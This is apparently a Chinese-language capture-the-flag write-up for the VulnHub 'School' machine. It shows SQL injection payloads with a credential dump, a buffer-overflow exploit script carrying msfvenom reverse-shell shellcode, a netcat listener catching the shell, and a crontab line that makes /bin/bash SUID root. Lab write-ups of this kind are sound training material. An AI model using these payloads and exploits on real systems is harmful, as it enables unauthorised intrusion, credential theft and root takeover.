---
date: 2025-05-27T08:01:16+08:00
title : 'VulnHub-School'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.31.12 -p 22,23,80 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-27 10:19 EDT
Nmap scan report for school (192.168.31.12)
Host is up (0.0010s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 de:b5:23:89:bb:9f:d4:1a:b5:04:53:d0:b7:5c:b0:3f (RSA)
|   256 16:09:14:ea:b9:fa:17:e9:45:39:5e:3b:b4:fd:11:0a (ECDSA)
|_  256 9f:66:5e:71:b9:12:5d:ed:70:5a:4f:5a:8d:0d:65:d5 (ED25519)
23/tcp open  telnet?
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, FourOhFourRequest, GenericLines, GetRequest, HTTPOptions, Help, JavaRMI, Kerberos, LANDesk-RC, LDAPBindReq, LDAPSearchReq, LPDString, NCP, NULL, NotesRPC, RPCCheck, RTSPRequest, SIPOptions, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServer, TerminalServerCookie, WMSRequest, X11Probe, afp, ms-sql-s, oracle-tns, tn3270:
|_    Verification Code:
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
| http-title: 404 Not Found
|_Requested resource was login.php
|_http-server-header: Apache/2.4.38 (Debian)
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port23-TCP:V=7.95%I=7%D=5/27%Time=6835CA04%P=x86_64-pc-linux-gnu%r(NULL
SF:,1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(GenericLines,
SF:1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(tn3270,1C,"Ver
SF:ification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(GetRequest,1C,"Verifi
SF:cation\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(HTTPOptions,1C,"Verifica
SF:tion\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(RTSPRequest,1C,"Verificati
SF:on\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(RPCCheck,1C,"Verification\x2
SF:0Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(DNSVersionBindReqTCP,1C,"Verifica
SF:tion\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(DNSStatusRequestTCP,1C,"Ve
SF:rification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(Help,1C,"Verificatio
SF:n\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(SSLSessionReq,1C,"Verificatio
SF:n\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(TerminalServerCookie,1C,"Veri
SF:fication\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(TLSSessionReq,1C,"Veri
SF:fication\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(Kerberos,1C,"Verificat
SF:ion\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(SMBProgNeg,1C,"Verification
SF:\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(X11Probe,1C,"Verification\x20C
SF:ode:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(FourOhFourRequest,1C,"Verification\
SF:x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(LPDString,1C,"Verification\x20C
SF:ode:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(LDAPSearchReq,1C,"Verification\x20C
SF:ode:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(LDAPBindReq,1C,"Verification\x20Cod
SF:e:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(SIPOptions,1C,"Verification\x20Code:\
SF:n\0\0\0\xee\x1e@\0\xe2\x1c")%r(LANDesk-RC,1C,"Verification\x20Code:\n\0
SF:\0\0\xee\x1e@\0\xe2\x1c")%r(TerminalServer,1C,"Verification\x20Code:\n\
SF:0\0\0\xee\x1e@\0\xe2\x1c")%r(NCP,1C,"Verification\x20Code:\n\0\0\0\xee\
SF:x1e@\0\xe2\x1c")%r(NotesRPC,1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\
SF:0\xe2\x1c")%r(JavaRMI,1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\
SF:x1c")%r(WMSRequest,1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c
SF:")%r(oracle-tns,1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%
SF:r(ms-sql-s,1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c")%r(afp
SF:,1C,"Verification\x20Code:\n\0\0\0\xee\x1e@\0\xe2\x1c");
MAC Address: 08:00:27:B4:80:C2 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.36 seconds
```

把登录包给 sqlmap 跑一下

```text
$ sqlmap -r sqltest --level 5 --batch
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.9.3#stable}
|_ -| . [)]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 10:23:28 /2025-05-27/

...
[10:23:41] [INFO] testing 'MySQL UNION query (20) - 81 to 100 columns'
POST parameter 'username' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 477 HTTP(s) requests:
---
Parameter: username (POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause (subquery - comment)
    Payload: username=aaa' AND 3571=(SELECT (CASE WHEN (3571=3571) THEN 3571 ELSE (SELECT 7407 UNION SELECT 8376) END))-- tfTA&password=aaa

    Type: error-based
    Title: MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: username=aaa' OR (SELECT 4216 FROM(SELECT COUNT(*),CONCAT(0x71717a6271,(SELECT (ELT(4216=4216,1))),0x71766b7871,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- fBqY&password=aaa

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=aaa' AND (SELECT 7379 FROM (SELECT(SLEEP(5)))YhhR)-- jZYE&password=aaa
---
[10:23:41] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian 10 (buster)
web application technology: Apache 2.4.38
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
[10:23:41] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.31.12'

[*] ending @ 10:23:41 /2025-05-27/

$ sqlmap -r sqltest --level 5 --batch -D student_attendance_db -T users -C 'id,username,password' --dump
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.9.3#stable}
|_ -| . [.]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 10:25:16 /2025-05-27/

[10:25:16] [INFO] parsing HTTP request from 'sqltest'
[10:25:16] [INFO] resuming back-end DBMS 'mysql'
[10:25:16] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: username (POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause (subquery - comment)
    Payload: username=aaa' AND 3571=(SELECT (CASE WHEN (3571=3571) THEN 3571 ELSE (SELECT 7407 UNION SELECT 8376) END))-- tfTA&password=aaa

    Type: error-based
    Title: MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: username=aaa' OR (SELECT 4216 FROM(SELECT COUNT(*),CONCAT(0x71717a6271,(SELECT (ELT(4216=4216,1))),0x71766b7871,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- fBqY&password=aaa

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=aaa' AND (SELECT 7379 FROM (SELECT(SLEEP(5)))YhhR)-- jZYE&password=aaa
---
[10:25:16] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian 10 (buster)
web application technology: Apache 2.4.38
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
[10:25:16] [INFO] fetching entries of column(s) 'id,password,username' for table 'users' in database 'student_attendance_db'
[10:25:16] [INFO] retrieved: '1'
[10:25:16] [INFO] retrieved: '0192023a7bbd73250516f069df18b500'
[10:25:16] [INFO] retrieved: 'admin'
[10:25:16] [INFO] retrieved: '2'
[10:25:16] [INFO] retrieved: 'af606ddc433ae6471f104872585cf880'
[10:25:16] [INFO] retrieved: 'jsmith@sample.com'
[10:25:16] [INFO] recognized possible password hashes in column 'password'
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N] N
do you want to crack them via a dictionary-based attack? [Y/n/q] Y
[10:25:16] [INFO] using hash method 'md5_generic_passwd'
what dictionary do you want to use?
[1] default dictionary file '/usr/share/sqlmap/data/txt/wordlist.tx_' (press Enter)
[2] custom dictionary file
[3] file with list of dictionary files
> 1
[10:25:16] [INFO] using default dictionary
do you want to use common password suffixes? (slow!) [y/N] N
[10:25:16] [INFO] starting dictionary-based cracking (md5_generic_passwd)
[10:25:16] [INFO] starting 12 processes
[10:25:17] [INFO] cracked password 'admin123' for user 'admin'
Database: student_attendance_db
Table: users
[2 entries]
+----+-------------------+---------------------------------------------+
| id | username          | password                                    |
+----+-------------------+---------------------------------------------+
| 1  | admin             | 0192023a7bbd73250516f069df18b500 (admin123) |
| 2  | jsmith@sample.com | af606ddc433ae6471f104872585cf880            |
+----+-------------------+---------------------------------------------+

[10:25:19] [INFO] table 'student_attendance_db.users' dumped to CSV file '/home/dingtom/.local/share/sqlmap/output/192.168.31.12/dump/student_attendance_db/users.csv'
[10:25:19] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.31.12'

[*] ending @ 10:25:19 /2025-05-27/
```

![截图 1](assets/001.png)

```text
index.php?page=site_settings
```

![截图 2](assets/002.png)

![截图 3](assets/003.png)

![截图 4](assets/004.png)

返回了一个地址，我们访问一下可以弹回shell

```text
(remote) www-data@school:/var/www/html/student_attendance/assets/uploads$ grep sh /etc/passwd
root:x:0:0:root:/root:/bin/bash
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
ppp:x:1000:1000:ppp,,,:/home/ppp:/bin/bash
fox:x:1001:1001::/home/fox:/bin/sh

(remote) www-data@school:/home$ ls -la
total 16
drwxr-xr-x  4 root root 4096 Nov  7  2020 .
drwxr-xr-x 18 root root 4096 Nov  3  2020 ..
drwxr-xr-x  2 fox  fox  4096 Nov  7  2020 fox
drwxr-xr-x  2 ppp  ppp  4096 Oct 10  2020 ppp

(remote) www-data@school:/home/fox$ cat local.txt
e4ed03b4852906b6cb716fc6ce0f9fd5

(remote) www-data@school:/root$ ls -la
total 36
drwxr-xr-x  4 root root 4096 Nov  7  2020 .
drwxr-xr-x 18 root root 4096 Nov  3  2020 ..
lrwxrwxrwx  1 root root    9 Nov  7  2020 .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
drwx------  2 root root 4096 Oct 27  2020 .ssh
-rw-------  1 root root  764 Nov  7  2020 .viminfo
drwxr-xr-x  4 root root 4096 May 27 15:17 .wine
-rw-------  1 root root   33 Nov  7  2020 proof.txt
-rwxr-xr-x  1 root root   61 Nov  3  2020 win
(remote) www-data@school:/root$ file win
win: ASCII text
(remote) www-data@school:/root$ cat win
while true
 do
  wine /opt/access/access.exe
  sleep 3
 done

(remote) www-data@school:/opt/access$ ls -la
total 88
drwxr-xr-x 2 root root  4096 Nov  7  2020 .
drwxr-xr-x 3 root root  4096 Nov  7  2020 ..
-rw-r--r-- 1 root root 51019 Nov  7  2020 access.exe
-rw-r--r-- 1 root root 28613 Nov  7  2020 funcs_access.dll

(remote) www-data@school:/opt/access$ python -m SimpleHTTPServer 9999
```

把这两个文件下载下来

用 IDA 调试一下

这里可以看出来我们可以指定一个 port

我们选用 local windows 的调试器然后添加参数

```text
$ nc 192.168.31.15 60000 > output
$ hexdump output
0000000 6556 6972 6966 6163 6974 6e6f 4320 646f
0000010 3a65 000a 0000 1eee 0040 1ce2
000001c
```

开始编写攻击代码

```text
exp.py
from pwn import *

r = remote('192.168.31.15', 60000)

hex_str = b"\x1e\xee\x00\x40\x1c\xe2"
r.recvuntil(hex_str)

test_payload = b'A' * 1000

r.sendline(test_payload)

r.interactive()
```

执行后没有任何反应

我们再添加一点

```text
exp.py
from pwn import *

r = remote('192.168.31.15', 60000)

hex_str = b"\x1e\xee\x00\x40\x1c\xe2"
r.recvuntil(hex_str)

test_payload = b'A' * 2000

r.sendline(test_payload)

r.interactive()
```

因为本地环境问题始终无法进行复现，win11 对内核有更高的保护限制

可以看一下 https://ajaysanchaniya.medium.com/school-1-vulnhub-machine-walkthrough-d63c9dc886c6 这篇文章

之后找 JMP ESP  取最后一个地址“625012DD”,将其转换为小端格式,“\xdd\x12\x50\x62”。

```text
badchar \x00\4d\x4f\x5f\x79\x7e\x7f

$ msfvenom -p windows/shell_reverse_tcp LHOST=192.168.31.187 LPORT=443 -f c -b "\x00\4d\x4f\x5f\x79\x7e\x7f" EXITFUNC=thread
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
Found 11 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai failed with A valid opcode permutation could not be found.
Attempting to encode payload with 1 iterations of x86/call4_dword_xor
x86/call4_dword_xor succeeded with size 348 (iteration=0)
x86/call4_dword_xor chosen with final size 348
Payload size: 348 bytes
Final size of c file: 1491 bytes
unsigned char buf[] =
"\x33\xc9\x83\xe9\xaf\xe8\xff\xff\xff\xff\xc0\x5e\x81\x76"
"\x0e\x7d\xd8\xce\xcf\x83\xee\xfc\xe2\xf4\x81\x30\x4c\xcf"
"\x7d\xd8\xae\x46\x98\xe9\x0e\xab\xf6\x88\xfe\x44\x2f\xd4"
"\x45\x9d\x69\x53\xbc\xe7\x72\x6f\x84\xe9\x4c\x27\x62\xf3"
"\x1c\xa4\xcc\xe3\x5d\x19\x01\xc2\x7c\x1f\x2c\x3d\x2f\x8f"
"\x45\x9d\x6d\x53\x84\xf3\xf6\x94\xdf\xb7\x9e\x90\xcf\x1e"
"\x2c\x53\x97\xef\x7c\x0b\x45\x86\x65\x3b\xf4\x86\xf6\xec"
"\x45\xce\xab\xe9\x31\x63\xbc\x17\xc3\xce\xba\xe0\x2e\xba"
"\x8b\xdb\xb3\x37\x46\xa5\xea\xba\x99\x80\x45\x97\x59\xd9"
"\x1d\xa9\xf6\xd4\x85\x44\x25\xc4\xcf\x1c\xf6\xdc\x45\xce"
"\xad\x51\x8a\xeb\x59\x83\x95\xae\x24\x82\x9f\x30\x9d\x87"
"\x91\x95\xf6\xca\x25\x42\x20\xb0\xfd\xfd\x7d\xd8\xa6\xb8"
"\x0e\xea\x91\x9b\x15\x94\xb9\xe9\x7a\x27\x1b\x77\xed\xd9"
"\xce\xcf\x54\x1c\x9a\x9f\x15\xf1\x4e\xa4\x7d\x27\x1b\x9f"
"\x2d\x88\x9e\x8f\x2d\x98\x9e\xa7\x97\xd7\x11\x2f\x82\x0d"
"\x59\xa5\x78\xb0\x0e\x67\x62\x63\xa6\xcd\x7d\xd9\x75\x46"
"\x9b\xb2\xde\x99\x2a\xb0\x57\x6a\x09\xb9\x31\x1a\xf8\x18"
"\xba\xc3\x82\x96\xc6\xba\x91\xb0\x3e\x7a\xdf\x8e\x31\x1a"
"\x15\xbb\xa3\xab\x7d\x51\x2d\x98\x2a\x8f\xff\x39\x17\xca"
"\x97\x99\x9f\x25\xa8\x08\x39\xfc\xf2\xce\x7c\x55\x8a\xeb"
"\x6d\x1e\xce\x8b\x29\x88\x98\x99\x2b\x9e\x98\x81\x2b\x8e"
"\x9d\x99\x15\xa1\x02\xf0\xfb\x27\x1b\x46\x9d\x96\x98\x89"
"\x82\xe8\xa6\xc7\xfa\xc5\xae\x30\xa8\x63\x2e\xd2\x57\xd2"
"\xa6\x69\xe8\x65\x53\x30\xa8\xe4\xc8\xb3\x77\x58\x35\x2f"
"\x08\xdd\x75\x88\x6e\xaa\xa1\xa5\x7d\x8b\x31\x1a";


exp2.py
#!/usr/bin/python2
import sys,socket
from time import sleep

shellcode = (
    "\x33\xc9\x83\xe9\xaf\xe8\xff\xff\xff\xff\xc0\x5e\x81\x76"
    "\x0e\x7d\xd8\xce\xcf\x83\xee\xfc\xe2\xf4\x81\x30\x4c\xcf"
    "\x7d\xd8\xae\x46\x98\xe9\x0e\xab\xf6\x88\xfe\x44\x2f\xd4"
    "\x45\x9d\x69\x53\xbc\xe7\x72\x6f\x84\xe9\x4c\x27\x62\xf3"
    "\x1c\xa4\xcc\xe3\x5d\x19\x01\xc2\x7c\x1f\x2c\x3d\x2f\x8f"
    "\x45\x9d\x6d\x53\x84\xf3\xf6\x94\xdf\xb7\x9e\x90\xcf\x1e"
    "\x2c\x53\x97\xef\x7c\x0b\x45\x86\x65\x3b\xf4\x86\xf6\xec"
    "\x45\xce\xab\xe9\x31\x63\xbc\x17\xc3\xce\xba\xe0\x2e\xba"
    "\x8b\xdb\xb3\x37\x46\xa5\xea\xba\x99\x80\x45\x97\x59\xd9"
    "\x1d\xa9\xf6\xd4\x85\x44\x25\xc4\xcf\x1c\xf6\xdc\x45\xce"
    "\xad\x51\x8a\xeb\x59\x83\x95\xae\x24\x82\x9f\x30\x9d\x87"
    "\x91\x95\xf6\xca\x25\x42\x20\xb0\xfd\xfd\x7d\xd8\xa6\xb8"
    "\x0e\xea\x91\x9b\x15\x94\xb9\xe9\x7a\x27\x1b\x77\xed\xd9"
    "\xce\xcf\x54\x1c\x9a\x9f\x15\xf1\x4e\xa4\x7d\x27\x1b\x9f"
    "\x2d\x88\x9e\x8f\x2d\x98\x9e\xa7\x97\xd7\x11\x2f\x82\x0d"
    "\x59\xa5\x78\xb0\x0e\x67\x62\x63\xa6\xcd\x7d\xd9\x75\x46"
    "\x9b\xb2\xde\x99\x2a\xb0\x57\x6a\x09\xb9\x31\x1a\xf8\x18"
    "\xba\xc3\x82\x96\xc6\xba\x91\xb0\x3e\x7a\xdf\x8e\x31\x1a"
    "\x15\xbb\xa3\xab\x7d\x51\x2d\x98\x2a\x8f\xff\x39\x17\xca"
    "\x97\x99\x9f\x25\xa8\x08\x39\xfc\xf2\xce\x7c\x55\x8a\xeb"
    "\x6d\x1e\xce\x8b\x29\x88\x98\x99\x2b\x9e\x98\x81\x2b\x8e"
    "\x9d\x99\x15\xa1\x02\xf0\xfb\x27\x1b\x46\x9d\x96\x98\x89"
    "\x82\xe8\xa6\xc7\xfa\xc5\xae\x30\xa8\x63\x2e\xd2\x57\xd2"
    "\xa6\x69\xe8\x65\x53\x30\xa8\xe4\xc8\xb3\x77\x58\x35\x2f"
    "\x08\xdd\x75\x88\x6e\xaa\xa1\xa5\x7d\x8b\x31\x1a"
    )
buffer = "A"* 1883 + "\xdd\x12\x50\x62" + "\x90" * 32 + shellcode

s=socket.socket(socket.AF_INET, socket.SOCK_STREAM)

s.connect(("192.168.31.12", 23))

s.send('Verification Code: '+ buffer)

s.close()

$ nc -lvnp 443
listening on [any] 443 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.12] 60912
Microsoft Windows 6.1.7601 (4.0)

Z:\>dir
Volume in drive Z has no label.
Volume Serial Number is 0000-0000

Directory of Z:\

07/11/2020     11:11  <DIR>         bin
07/11/2020     11:08  <DIR>         boot
27/05/2025     15:16  <DIR>         etc
07/11/2020     11:11  <DIR>         home
07/11/2020     11:08    25,913,409  initrd.img
10/10/2020     15:56    25,820,880  initrd.img.old
07/11/2020     11:10  <DIR>         lib
10/10/2020     15:54  <DIR>         lib32
10/10/2020     15:54  <DIR>         lib64
10/10/2020     15:54  <DIR>         libx32
10/10/2020     15:54  <DIR>         lost+found
10/10/2020     15:54  <DIR>         media
10/10/2020     15:54  <DIR>         mnt
07/11/2020     08:35  <DIR>         opt
07/11/2020     11:13  <DIR>         root
27/05/2025     15:16  <DIR>         run
07/11/2020     11:11  <DIR>         sbin
10/10/2020     15:54  <DIR>         srv
27/05/2025     17:39  <DIR>         tmp
10/10/2020     15:54  <DIR>         usr
03/11/2020     14:43  <DIR>         var
17/09/2020     22:42     5,274,864  vmlinuz
24/07/2020     19:46     5,274,864  vmlinuz.old
       4 files               62,284,017 bytes
      19 directories      6,200,098,816 bytes free

Z:\>echo * * * * * root chmod +s /bin/bash >> etc\crontab
(remote) www-data@school:/tmp$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1168776 Apr 18  2019 /bin/bash
```

不能写 /etc/passwd 因为后面会有  ^M$, windows 的结束号不一样

```text
(remote) root@school:/root# cat proof.txt
ccc34dede451108a8fe6f75d6ea7d2ae
```
